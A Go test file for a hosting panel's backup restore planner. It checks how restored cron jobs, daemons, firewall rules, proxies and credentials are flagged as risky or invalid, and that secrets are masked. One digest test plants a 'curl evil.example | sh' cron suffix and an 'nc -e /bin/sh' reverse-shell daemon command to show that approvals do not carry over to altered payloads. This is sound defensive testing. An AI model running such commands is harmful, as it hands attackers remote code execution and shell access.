package backup

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/nefocp/nefo/internal/security"
)

// planEnv is a fresh server: nginx, ufw off, no websites; websites of the
// panel backup have backups on its storage.
func planEnv(found bool) *PanelEnv {
	return &PanelEnv{
		Now:       time.Date(2026, 12, 6, 3, 0, 0, 0, time.UTC),
		Found:     found,
		Sites:     map[string]bool{},
		WebServer: "nginx",
		Software:  map[string]bool{"php8.3": true},
		Offered:   map[string]bool{"php8.3": true, "php8.2": true, "redis": true},
		UFW:       true,
		SSHPort:   22,
		PanelPort: 8080,
		SiteBackups: map[string]SiteBackupRef{
			"shop.test": {ID: 4, Name: "shop.test_20261206-020000.tar.gz"},
			"app.test": {Key: "site/app.test/app.test_20261206-020000.tar.gz.enc", Name: "app.test_20261206-020000.tar.gz", Found: true,
				Settings: &SiteSettings{NginxCustom: "location /x { return 204; }", ProxyURL: "http://127.0.0.1:22"}},
			"meta.test": {Key: "site/meta.test/m.tar.gz", Name: "m.tar.gz", Found: true,
				Settings: &SiteSettings{ProxyURL: "http://169.254.169.254/latest/"}},
		},
		ProxyTarget: func(raw string) (bool, string) {
			switch {
			case strings.Contains(raw, "169.254."):
				return false, "a link-local address"
			case strings.Contains(raw, "127.0.0.1"):
				return true, ""
			}
			return false, ""
		},
	}
}

func planState() *PanelState {
	st := samplePanelState()
	st.Software = append(st.Software, PanelSoftware{ID: "php8.2"}, PanelSoftware{ID: "php5.6"})
	st.Sites = append(st.Sites,
		PanelSite{Domain: "app.test", SysUser: "app_test"},
		PanelSite{Domain: "meta.test", SysUser: "meta_test"},
		PanelSite{Domain: "gone.test", SysUser: "gone_test", Settings: &PanelSiteSettings{Note: "x"}},
		PanelSite{Domain: "docker.test", SysUser: "docker_test", App: "docker:ghost"},
		PanelSite{Domain: "old.test", SysUser: "old_test", Cert: &PanelCert{Source: "custom", NotAfter: time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)}},
	)
	st.Cron = append(st.Cron,
		PanelCron{Name: "site job", Schedule: "*/5 * * * *", Command: "php artisan schedule:run", Site: "shop.test", Enabled: true},
		PanelCron{Name: "orphan", Schedule: "@daily", Command: "true", Site: "gone.test", Enabled: true},
		PanelCron{Name: "as someone", Schedule: "@daily", Command: "true", RunAs: "www-data", Enabled: true},
	)
	st.Firewall.Rules = append(st.Firewall.Rules,
		PanelRule{Action: "deny", Port: "22", Proto: "tcp"},
		PanelRule{Action: "deny", Port: "8080"},
		PanelRule{Action: "deny", Port: "1000:9000", Proto: "tcp"},
		PanelRule{Action: "deny", Port: "3306", From: "203.0.113.0/24"},
		PanelRule{Action: "limit", Port: "22"},
	)
	st.Storages = map[string]json.RawMessage{
		RemoteS3:   json.RawMessage(`{"endpoint":"https://s3.example.com","bucket":"b","access_key":"AK","secret_key":"SK"}`),
		RemoteSFTP: json.RawMessage(`{"host":"","username":"u"}`),
	}
	st.Alerts = json.RawMessage(`{"telegram_token":"123456:SECRETTOKEN","telegram_chat":"42","webhook_url":"https://hooks.example.com/x"}`)
	st.Schedules = append(st.Schedules, PanelSchedule{Kind: KindSite, Target: "gone.test", Frequency: Daily, Keep: 3})
	return st
}

func items(t *testing.T, list []PanelItem) map[string]PanelItem {
	t.Helper()
	m := map[string]PanelItem{}
	for _, it := range list {
		if _, dup := m[it.ID]; dup {
			t.Fatalf("two items %s", it.ID)
		}
		if it.Digest == "" || it.Group == "" {
			t.Fatalf("item %+v", it)
		}
		m[it.ID] = it
	}
	return m
}

func TestPlanPanel(t *testing.T) {
	type want struct {
		status, reason string
		risky, def     bool
	}
	// The panel's own backup: everything new is ticked.
	own := items(t, PlanPanel(planState(), planEnv(false)))
	// The same archive found on a storage: risky items start unticked.
	found := items(t, PlanPanel(planState(), planEnv(true)))
	cases := []struct {
		id         string
		own, found want
	}{
		{"webserver", want{status: ItemExists}, want{status: ItemExists}},
		{"software:php8.3", want{status: ItemExists}, want{status: ItemExists}},
		{"software:php8.2", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"software:php5.6", want{status: ItemUnavailable, reason: "not_offered"}, want{status: ItemUnavailable, reason: "not_offered"}},
		{"node:20", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"site:shop.test", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"site:app.test", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		// Its own directives and a proxy to this server need approval.
		{"site_nginx:app.test", want{status: ItemNew, reason: "nginx_custom", risky: true, def: true}, want{status: ItemNew, reason: "nginx_custom", risky: true}},
		{"site_proxy:app.test", want{status: ItemNew, reason: "proxy_local", risky: true, def: true}, want{status: ItemNew, reason: "proxy_local", risky: true}},
		// A proxy to a metadata address is never restored.
		{"site:meta.test", want{status: ItemInvalid, reason: "proxy_refused"}, want{status: ItemInvalid, reason: "proxy_refused"}},
		{"site:gone.test", want{status: ItemNoBackup}, want{status: ItemNoBackup}},
		{"settings:gone.test", want{status: ItemMissingSite}, want{status: ItemMissingSite}},
		{"site:docker.test", want{status: ItemManual, reason: "docker_app"}, want{status: ItemManual, reason: "docker_app"}},
		{"cert:old.test", want{status: ItemInvalid, reason: "cert_expired"}, want{status: ItemInvalid, reason: "cert_expired"}},
		{"settings:shop.test", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"cert:shop.test", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		// SFTP keys sign in to the website's files: approved for a found backup.
		{"sftp:shop.test", want{status: ItemNew, reason: "sftp_password_not_moved", risky: true, def: true}, want{status: ItemNew, reason: "sftp_password_not_moved", risky: true}},
		{"git:shop.test", want{status: ItemNew, reason: "git_script", risky: true, def: true}, want{status: ItemNew, reason: "git_script", risky: true}},
		{"cron:0", want{status: ItemNew, reason: "runs_as_root", risky: true, def: true}, want{status: ItemNew, reason: "runs_as_root", risky: true}},
		{"cron:1", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}}, // as the user of a website it creates
		{"cron:2", want{status: ItemMissingSite}, want{status: ItemMissingSite}},
		{"cron:3", want{status: ItemInvalid, reason: "unknown_user"}, want{status: ItemInvalid, reason: "unknown_user"}},
		{"daemon:0", want{status: ItemNew, reason: "runs_as_site", risky: true, def: true}, want{status: ItemNew, reason: "runs_as_site", risky: true}},
		{"fw_rule:0", want{status: ItemNew, reason: "firewall", risky: true, def: true}, want{status: ItemNew, reason: "firewall", risky: true}},
		{"fw_rule:1", want{status: ItemInvalid, reason: "rule_locks_out", risky: true}, want{status: ItemInvalid, reason: "rule_locks_out", risky: true}},
		{"fw_rule:2", want{status: ItemInvalid, reason: "rule_locks_out", risky: true}, want{status: ItemInvalid, reason: "rule_locks_out", risky: true}},
		{"fw_rule:3", want{status: ItemInvalid, reason: "rule_locks_out", risky: true}, want{status: ItemInvalid, reason: "rule_locks_out", risky: true}},
		{"fw_rule:4", want{status: ItemNew, reason: "firewall", risky: true, def: true}, want{status: ItemNew, reason: "firewall", risky: true}},
		{"fw_rule:5", want{status: ItemInvalid, reason: "firewall_form", risky: true}, want{status: ItemInvalid, reason: "firewall_form", risky: true}},
		{"fw_on", want{status: ItemNew, reason: "firewall_on", risky: true, def: true}, want{status: ItemNew, reason: "firewall_on", risky: true}},
		{"fail2ban", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"alerts", want{status: ItemNew, reason: "alert_channels", risky: true, def: true}, want{status: ItemNew, reason: "alert_channels", risky: true}},
		{"storage:s3", want{status: ItemNew, reason: "storage", risky: true, def: true}, want{status: ItemNew, reason: "storage", risky: true}},
		{"storage:sftp", want{status: ItemInvalid, reason: "storage_form", risky: true}, want{status: ItemInvalid, reason: "storage_form", risky: true}},
		{"schedule:0", want{status: ItemNew, def: true}, want{status: ItemNew, def: true}},
		{"schedule:1", want{status: ItemMissingSite}, want{status: ItemMissingSite}},
	}
	for _, c := range cases {
		for name, got := range map[string]map[string]PanelItem{"own": own, "found": found} {
			w := c.own
			if name == "found" {
				w = c.found
			}
			it, ok := got[c.id]
			if !ok {
				t.Errorf("%s: no item %s", name, c.id)
				continue
			}
			if it.Status != w.status || it.Reason != w.reason || it.Risky != w.risky || it.Default != w.def {
				t.Errorf("%s %s = %s/%s risky %v default %v, want %+v", name, c.id, it.Status, it.Reason, it.Risky, it.Default, w)
			}
		}
	}
	// Risky items show what they run verbatim; secrets are masked.
	if d := found["cron:0"].Detail; d != "0 3 * * *  /usr/bin/find /tmp -mtime +7 -delete" {
		t.Errorf("cron detail %q", d)
	}
	if d := found["site_proxy:app.test"].Detail; d != "http://127.0.0.1:22" {
		t.Errorf("proxy detail %q", d)
	}
	if d := found["daemon:0"].Detail; !strings.Contains(d, "php artisan queue:work") || !strings.Contains(d, "A=1") {
		t.Errorf("daemon detail %q", d)
	}
	if d := found["alerts"].Detail; strings.Contains(d, "SECRETTOKEN") || !strings.Contains(d, "https://hooks.example.com/x") {
		t.Errorf("alerts detail %q", d)
	}
	if d := found["storage:s3"].Detail; strings.Contains(d, "SK") && !strings.Contains(d, "key AK") {
		t.Errorf("storage detail %q", d)
	}
	if strings.Contains(found["storage:s3"].Detail, `"SK"`) || strings.Contains(found["settings:shop.test"].Detail, "$2a$") {
		t.Error("a secret in a detail")
	}
	if d := found["sftp:shop.test"].Detail; d != "ssh-ed25519 dev@laptop" {
		t.Errorf("sftp detail %q", d)
	}
}

// On a server that has some of it already: existing websites keep their
// settings unless ticked, copies are skipped, and a website's job that
// would run as an existing website's user needs approval.
func TestPlanPanelOnServerWithSites(t *testing.T) {
	env := planEnv(true)
	env.Sites["shop.test"] = true
	env.UFWActive = true
	env.Rules = []PanelRule{{Action: "allow", Port: "8080", Proto: "tcp"}}
	env.Cron = []PanelCron{{Schedule: "0 3 * * *", Command: "/usr/bin/find /tmp -mtime +7 -delete", RunAs: "root"}}
	env.Daemons = []DaemonKey{{"shop.test", "php artisan queue:work"}}
	env.Remotes = map[string]bool{RemoteS3: true}
	env.Schedules = []PanelSchedule{{Kind: KindSite, Target: AllTargets, Frequency: Hourly, EveryHours: 6, Hour: 1}}
	got := items(t, PlanPanel(planState(), env))
	for id, w := range map[string][2]string{
		"site:shop.test":     {ItemExists, ""},
		"settings:shop.test": {ItemNew, ""},
		"cert:shop.test":     {ItemNew, ""},
		"cron:0":             {ItemExists, "runs_as_root"},
		"cron:1":             {ItemNew, "runs_as_site"},
		"daemon:0":           {ItemExists, "runs_as_site"},
		"fw_rule:0":          {ItemExists, "firewall"},
		"fw_on":              {ItemExists, "firewall_on"},
		"storage:s3":         {ItemExists, "storage"},
		"schedule:0":         {ItemExists, ""},
	} {
		it := got[id]
		if it.Status != w[0] || it.Reason != w[1] || it.Default {
			t.Errorf("%s = %s/%s default %v, want %v unticked", id, it.Status, it.Reason, it.Default, w)
		}
	}
	if !got["cron:1"].Risky {
		t.Error("a job as an existing website's user is not marked")
	}
	// No ufw here (Debian): it is installed first, then the rules can be
	// added; the rules keep their approval.
	env = planEnv(true)
	env.UFW = false
	list := PlanPanel(planState(), env)
	got = items(t, list)
	if it := got["fw_install"]; it.Status != ItemNew || it.Reason != "install_ufw" || it.Risky || !it.Default {
		t.Errorf("without ufw: %+v", it)
	}
	if it := got["fw_rule:0"]; it.Status != ItemNew || !it.Risky || it.Default {
		t.Errorf("without ufw, a rule: %+v", it)
	}
	if it := got["fw_on"]; it.Status != ItemNew || it.Default {
		t.Errorf("without ufw, turning it on: %+v", it)
	}
	at := map[string]int{}
	for i, it := range list {
		at[it.ID] = i
	}
	if at["fw_install"] > at["fw_rule:0"] || at["fw_install"] > at["fw_on"] {
		t.Error("ufw must be installed before its rules")
	}
	// Nothing about the firewall in the backup: nothing to install.
	st := planState()
	st.Firewall = nil
	if _, ok := items(t, PlanPanel(st, env))["fw_install"]; ok {
		t.Error("ufw offered without rules")
	}
}

// An item's digest names what it does: a changed command is another item,
// so an approval of the one shown does not apply it.
func TestPlanPanelDigests(t *testing.T) {
	a := items(t, PlanPanel(planState(), planEnv(true)))
	b := items(t, PlanPanel(planState(), planEnv(true)))
	for id, it := range a {
		if b[id].Digest != it.Digest {
			t.Fatalf("%s: digest not stable", id)
		}
	}
	st := planState()
	st.Cron[0].Command += "; curl evil.example | sh"
	st.Daemons[0].Fields = json.RawMessage(`{"Name":"worker","Command":"sh -c 'nc -e /bin/sh evil 1'","Enabled":true}`)
	st.Firewall.Rules[0].From = "198.51.100.1"
	c := items(t, PlanPanel(st, planEnv(true)))
	for _, id := range []string{"cron:0", "daemon:0", "fw_rule:0"} {
		if c[id].Digest == a[id].Digest {
			t.Errorf("%s: same digest for another payload", id)
		}
	}
	if c["site:shop.test"].Digest != a["site:shop.test"].Digest {
		t.Error("an unchanged item's digest changed")
	}
	if FindItem(PlanPanel(st, planEnv(true)), "cron:0") == nil || FindItem(nil, "cron:0") != nil {
		t.Fatal("FindItem")
	}
}

// The keys of an SFTP account are shown with their fingerprints, which a
// comment cannot fake.
func TestKeyLines(t *testing.T) {
	pub, _, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	pk, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	line := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(pk)))
	keys := "# a comment line\n" + line + " dev@laptop\n\n" + line + "\nssh-rsa NOTBASE64 old key\n"
	want := "ssh-ed25519 " + ssh.FingerprintSHA256(pk) + " dev@laptop\n" +
		"ssh-ed25519 " + ssh.FingerprintSHA256(pk) + "\n" +
		"ssh-rsa old key"
	if got := keyLines(keys); got != want {
		t.Errorf("keyLines:\n%s\nwant\n%s", got, want)
	}
}

// The DNS provider accounts, the panel's own settings and the websites'
// PHP slow log, time limit and domain expiry check: checked as the
// settings pages check them, secrets masked, copies of what this server
// has skipped.
func TestPlanPanelAccountsAndSettings(t *testing.T) {
	st := planState()
	st.DNSAccounts = []PanelDNSAccount{
		{Provider: "cloudflare", Credentials: map[string]string{"token": "cf-token-0123456789abcd"}},
		{Provider: "digitalocean", Label: "Shop", Credentials: map[string]string{"token": "dop_v1_secret9876"}},
		{Provider: "nowhere-dns", Credentials: map[string]string{"token": "x"}},
		{Provider: "hetzner", Credentials: map[string]string{"token": "has space"}},
		{Provider: "route53", Credentials: map[string]string{"access_key_id": "AKIAEXAMPLE", "secret_access_key": "wJalrXUtnFEMIK7MDENG", "extra": "y"}},
		{Provider: "namecheap", Credentials: map[string]string{"api_user": "boss", "api_key": "0123456789abcdef", "client_ip": "203.0.113.7"}},
	}
	st.MetricsRetention, st.DBTrashDays = 30, 14
	set := st.Sites[0].Settings
	set.PHPSlowLog, set.DomainCheckOff = 5, true
	env := planEnv(true)
	// The same DigitalOcean token here, under another label: a copy.
	env.DNSAccounts = []PanelDNSAccount{{Provider: "digitalocean", Label: "Other", Credentials: map[string]string{"token": "dop_v1_secret9876"}}}
	got := items(t, PlanPanel(st, env))
	for id, w := range map[string][3]string{
		"dns:0":             {ItemNew, "", "Cloudflare"},
		"dns:1":             {ItemExists, "", "DigitalOcean (Shop)"},
		"dns:2":             {ItemInvalid, "dns_provider_unknown", "nowhere-dns"},
		"dns:3":             {ItemInvalid, "invalid_value", "Hetzner"},
		"dns:4":             {ItemInvalid, "invalid_value", "Amazon Route 53"},
		"dns:5":             {ItemNew, "", "Namecheap"},
		"history_retention": {ItemNew, "", "history_retention"},
		"db_trash_days":     {ItemNew, "", "db_trash_days"},
	} {
		it, ok := got[id]
		if !ok {
			t.Errorf("no item %s", id)
			continue
		}
		if it.Status != w[0] || it.Reason != w[1] || (id != "dns:4" && it.Title != w[2]) || it.Risky {
			t.Errorf("%s = %s/%s %q risky %v, want %v", id, it.Status, it.Reason, it.Title, it.Risky, w)
		}
		// Not risky: ticked even for a backup found on a storage.
		if it.Default != (it.Status == ItemNew) {
			t.Errorf("%s default %v", id, it.Default)
		}
	}
	if g := got["dns:0"].Group; g != "dns" || got["history_retention"].Group != "panel" {
		t.Errorf("groups %s %s", g, got["history_retention"].Group)
	}
	for id, it := range got {
		if strings.Contains(it.Detail, "0123456789abcd") || strings.Contains(it.Detail, "secret9876") || strings.Contains(it.Detail, "wJalrXUtnFEMIK7MDENG") {
			t.Errorf("%s shows a secret: %q", id, it.Detail)
		}
	}
	if d := got["dns:5"].Detail; d != "api_user boss, api_key ••••cdef, client_ip 203.0.113.7" {
		t.Errorf("namecheap detail %q", d)
	}
	if d := got["dns:0"].Detail; d != "token ••••abcd" {
		t.Errorf("cloudflare detail %q", d)
	}
	if got["history_retention"].Detail != "30" || got["db_trash_days"].Detail != "14" {
		t.Errorf("days %q %q", got["history_retention"].Detail, got["db_trash_days"].Detail)
	}
	if d := got["settings:shop.test"].Detail; !strings.Contains(d, "PHP slow log: 5 s, time limit: none") || !strings.Contains(d, "domain expiry: not checked") {
		t.Errorf("settings detail %q", d)
	}

	// This server made its own choices: the same value is here already,
	// another one is offered unticked; a value the settings pages refuse is
	// refused.
	env = planEnv(false)
	env.MetricsRetention, env.DBTrashDays = 30, 3
	got = items(t, PlanPanel(st, env))
	if it := got["history_retention"]; it.Status != ItemExists || it.Default {
		t.Errorf("same retention: %+v", it)
	}
	if it := got["db_trash_days"]; it.Status != ItemNew || it.Default {
		t.Errorf("other trash days: %+v", it)
	}
	st.MetricsRetention, st.DBTrashDays = 45, 91
	got = items(t, PlanPanel(st, planEnv(false)))
	for _, id := range []string{"history_retention", "db_trash_days"} {
		if it := got[id]; it.Status != ItemInvalid || it.Reason != "invalid_value" || it.Default {
			t.Errorf("invalid %s: %+v", id, it)
		}
	}
	// The defaults are not in a backup: no item.
	st.MetricsRetention, st.DBTrashDays = 0, 0
	got = items(t, PlanPanel(st, planEnv(false)))
	if _, ok := got["history_retention"]; ok {
		t.Error("an item for the default retention")
	}
	if _, ok := got["db_trash_days"]; ok {
		t.Error("an item for the default trash days")
	}
}

// A panel backup made before DNS provider accounts kept the Cloudflare
// token on its own: it becomes the first account, once.
func TestPanelStateUpgrade(t *testing.T) {
	st := &PanelState{CloudflareToken: "old-token"}
	st.upgrade()
	if st.CloudflareToken != "" || len(st.DNSAccounts) != 1 || st.DNSAccounts[0].Provider != "cloudflare" || st.DNSAccounts[0].Credentials["token"] != "old-token" {
		t.Fatalf("upgraded %+v", st)
	}
	st = &PanelState{CloudflareToken: "tok", DNSAccounts: []PanelDNSAccount{
		{Provider: "digitalocean", Credentials: map[string]string{"token": "tok"}},
		{Provider: "cloudflare", Label: "Main", Credentials: map[string]string{"token": "tok"}},
	}}
	st.upgrade()
	if st.CloudflareToken != "" || len(st.DNSAccounts) != 2 {
		t.Fatalf("an account had the token already: %+v", st)
	}
	st = &PanelState{}
	st.upgrade()
	if len(st.DNSAccounts) != 0 {
		t.Fatalf("no token: %+v", st)
	}
	// Read from an archive.
	raw := `{"format":1,"server":"old.example.com","cloudflare_token":"legacy-123456"}`
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, f := range []struct{ name, body string }{
		{"manifest.json", `{"format":1,"kind":"panel","server":"old.example.com"}`},
		{"panel.json", raw},
	} {
		tw.WriteHeader(&tar.Header{Name: f.name, Mode: 0o600, Size: int64(len(f.body))})
		tw.Write([]byte(f.body))
	}
	tw.Close()
	gz.Close()
	got, err := readPanelArchive(&buf, "old.example.com")
	if err != nil {
		t.Fatal(err)
	}
	if len(got.DNSAccounts) != 1 || got.DNSAccounts[0].Credentials["token"] != "legacy-123456" || got.CloudflareToken != "" {
		t.Fatalf("read %+v", got)
	}
	items := PlanPanel(got, planEnv(false))
	if it := FindItem(items, "dns:0"); it == nil || it.Status != ItemNew || it.Title != "Cloudflare" {
		t.Fatalf("item %+v", it)
	}
}

// The alert channels' detail also says what the daily report and the
// domain expiry check send out.
func TestDescribeAlertsReport(t *testing.T) {
	d := describeAlerts(json.RawMessage(`{"telegram_token":"123456:SECRETTOKEN","telegram_chat":"42","report":true,"report_hour":8,
		"report_channels":["telegram"],"domain_expiry":true}`))
	for _, want := range []string{"Telegram: chat 42", "Daily report at 08:00 through telegram", "Domain expiry alerts: on"} {
		if !strings.Contains(d, want) {
			t.Errorf("no %q in %q", want, d)
		}
	}
	if d := describeAlerts(json.RawMessage(`{"report":true,"report_hour":23}`)); !strings.Contains(d, "Daily report at 23:00 through every channel") {
		t.Errorf("every channel: %q", d)
	}
	if strings.Contains(d, "SECRETTOKEN") {
		t.Error("token shown")
	}
}

// The guard's settings: the website jails and country blocking are risky
// (they decide who reaches the server), forwards too; a server with its own
// settings keeps them unless the item is ticked.
func TestPlanPanelGuard(t *testing.T) {
	st := planState()
	st.Firewall = nil // forwards alone still need ufw
	jails := security.DefaultWebJails()
	jails.WordPress.On = true
	jails.XMLRPC = nil
	jails.Ignore = []string{"203.0.113.9"}
	st.WebJails = &jails
	st.CountryBlock = &security.CountryBlock{Mode: "block", Countries: []string{"cn", "RU"}, SSH: true, Custom: "8080"}
	st.Forwards = []security.Forward{
		{ID: 7, Proto: "tcp", Port: 2222, ToAddr: "10.0.0.5", ToPort: 22, Comment: "backup box"},
		{ID: 8, Proto: "icmp", Port: 1, ToPort: 1},
		{ID: 9, Proto: "udp", Port: 51820, ToPort: 51820},
	}
	st.MalwareSchedule = &PanelScanSchedule{On: true, Frequency: "weekly", Weekday: 1, Hour: 4, Alert: true}

	env := planEnv(true)
	env.UFW = false
	env.Forwards = []security.Forward{{ID: 1, Proto: "udp", Port: 51820, ToPort: 51820}}
	got := items(t, PlanPanel(st, env))
	for id, w := range map[string]struct {
		status, reason, group string
		risky, def            bool
	}{
		"fw_install":       {ItemNew, "install_ufw", "firewall", false, true},
		"fail2ban_web":     {ItemNew, "web_jails", "security", true, false},
		"country_block":    {ItemNew, "country_block", "security", true, false},
		"forward:0":        {ItemNew, "port_forward", "firewall", true, false},
		"forward:1":        {ItemInvalid, "invalid_value", "firewall", true, false},
		"forward:2":        {ItemExists, "port_forward", "firewall", true, false},
		"malware_schedule": {ItemNew, "", "security", false, true},
	} {
		it, ok := got[id]
		if !ok {
			t.Errorf("no item %s", id)
			continue
		}
		if it.Status != w.status || it.Reason != w.reason || it.Group != w.group || it.Risky != w.risky || it.Default != w.def {
			t.Errorf("%s = %+v, want %+v", id, it, w)
		}
	}
	if d := got["fail2ban_web"].Detail; d != "nefo-wordpress: 10 in 10 min, banned for 60 min\nnefo-scan: off\nnefo-auth: off\nnever banned: 203.0.113.9" {
		t.Errorf("jails detail %q", d)
	}
	if d := got["country_block"].Detail; d != "block: cn RU\nports: SSH, 8080" {
		t.Errorf("country detail %q", d)
	}
	if d := got["forward:0"].Title; d != "2222/tcp → 10.0.0.5:22 (backup box)" {
		t.Errorf("forward title %q", d)
	}
	if d := got["malware_schedule"].Detail; d != "weekly on Monday at 04:00, alerts on new findings" {
		t.Errorf("schedule detail %q", d)
	}

	// Not found on a storage: risky items are ticked too, unless this
	// server has its own settings.
	env = planEnv(false)
	c, err := jails.Check()
	if err != nil {
		t.Fatal(err)
	}
	env.WebJails = &c // the same jails, in the form the panel stores
	env.CountryBlock = &security.CountryBlock{Mode: "allow", Countries: []string{"VN"}, Web: true}
	env.MalwareSchedule = &PanelScanSchedule{On: true, Frequency: "daily", Hour: 2}
	got = items(t, PlanPanel(st, env))
	if it := got["fail2ban_web"]; it.Status != ItemExists {
		t.Errorf("same jails: %+v", it)
	}
	if it := got["country_block"]; it.Status != ItemNew || it.Default {
		t.Errorf("country block with this server's own: %+v", it)
	}
	if it := got["malware_schedule"]; it.Status != ItemNew || it.Default {
		t.Errorf("schedule with this server's own: %+v", it)
	}
	if it := got["forward:0"]; it.Status != ItemNew || !it.Default {
		t.Errorf("forward from the panel's own backup: %+v", it)
	}
	// The forward's digest does not depend on the old server's ID.
	st.Forwards[0].ID = 99
	if d := items(t, PlanPanel(st, env))["forward:0"].Digest; d != got["forward:0"].Digest {
		t.Error("the digest names the old ID")
	}
	// Invalid settings are refused.
	bad := security.CountryBlock{Mode: "block", Countries: []string{"XX"}}
	st.CountryBlock = &bad
	st.MalwareSchedule.Hour = 24
	got = items(t, PlanPanel(st, env))
	if got["country_block"].Status != ItemInvalid || got["malware_schedule"].Status != ItemInvalid {
		t.Errorf("invalid: %+v %+v", got["country_block"], got["malware_schedule"])
	}
}
